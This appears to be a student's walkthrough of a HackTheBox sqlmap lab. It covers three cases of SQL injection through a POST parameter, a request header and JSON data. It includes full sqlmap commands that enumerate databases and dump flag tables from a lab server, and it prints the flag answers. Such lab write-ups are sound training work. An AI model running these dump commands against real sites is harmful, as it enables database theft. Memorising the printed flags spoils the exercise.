---
order: 2
---

We have 3 questions in this section, first one...


![[Pasted image 20261203162048.png]]

ok, this what I got when case2 opened

![[Pasted image 20261203162200.png]]

there is post parameter called <span style="color: red; font-weight:bold;">id</span>, we want to examine it

ok, we can start with taking a copy from our post req exists in network tab

![[Pasted image 20261203162827.png]]

we want data of flag2 table so, first we should to know what are dbs exist 

we can run this 

```bash
sqlmap 'http://154.57.164.79:34669/case2.php'   --compressed   -X POST   -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0'   -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'   -H 'Accept-Language: en-US,en;q=0.5'   -H 'Accept-Encoding: gzip, deflate'   -H 'Referer: http://154.57.164.79:34669/case2.php'   -H 'Content-Type: application/x-www-form-urlencoded'   -H 'Origin: http://154.57.164.79:34669'   -H 'DNT: 1'   -H 'Connection: keep-alive'   -H 'Upgrade-Insecure-Requests: 1'   -H 'Priority: u=0, i'   --data-raw 'id=1*' --dbs
```

we got that there are two dbs, one by default <span style="color: red; font-weight:bold;">information_schema</span> and one we should dive deep into it, <span style="color: red; font-weight:bold;">testdb</span> 

![[Pasted image 20261203164828.png]]

now we can run 

```bash
sqlmap 'http://154.57.164.79:34669/case2.php'   --compressed   -X POST   -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0'   -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'   -H 'Accept-Language: en-US,en;q=0.5'   -H 'Accept-Encoding: gzip, deflate'   -H 'Referer: http://154.57.164.79:34669/case2.php'   -H 'Content-Type: application/x-www-form-urlencoded'   -H 'Origin: http://154.57.164.79:34669'   -H 'DNT: 1'   -H 'Connection: keep-alive'   -H 'Upgrade-Insecure-Requests: 1'   -H 'Priority: u=0, i'   --data-raw 'id=1*' -D testdb -T flag2 --dump
```

we got this output 

![[Pasted image 20261203165448.png]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{700_much_c0n6r475_0n_p057_r3qu357}</span>
















![[Pasted image 20261203165721.png]]

this what case3 contains 

![[Pasted image 20261203170216.png]]

ok, now the vulnerable param is in req header and we want to get content of flag3 table.

as before we can start with taking a copy from the req and enumerate for dbs 

![[Pasted image 20261203173529.png]]

We found the same dbs as before, now we can keep digging to get flag of flag3 table

![[Pasted image 20261203175204.png]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{c00k13_m0n573r_15_7h1nk1n6_0f_6r475}</span>















![[Pasted image 20261203181035.png]]


in this question the vulnerable param is id in json data 

![[Pasted image 20261203181415.png]]

Steps to find the flag won't be changed from previous 

1- take copy from the post req
2- run sqlmap to get dbs
3- get content of flag4 table 

![[Pasted image 20261203182244.png]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{j450n_v00rh335_53nd5_6r475}</span>

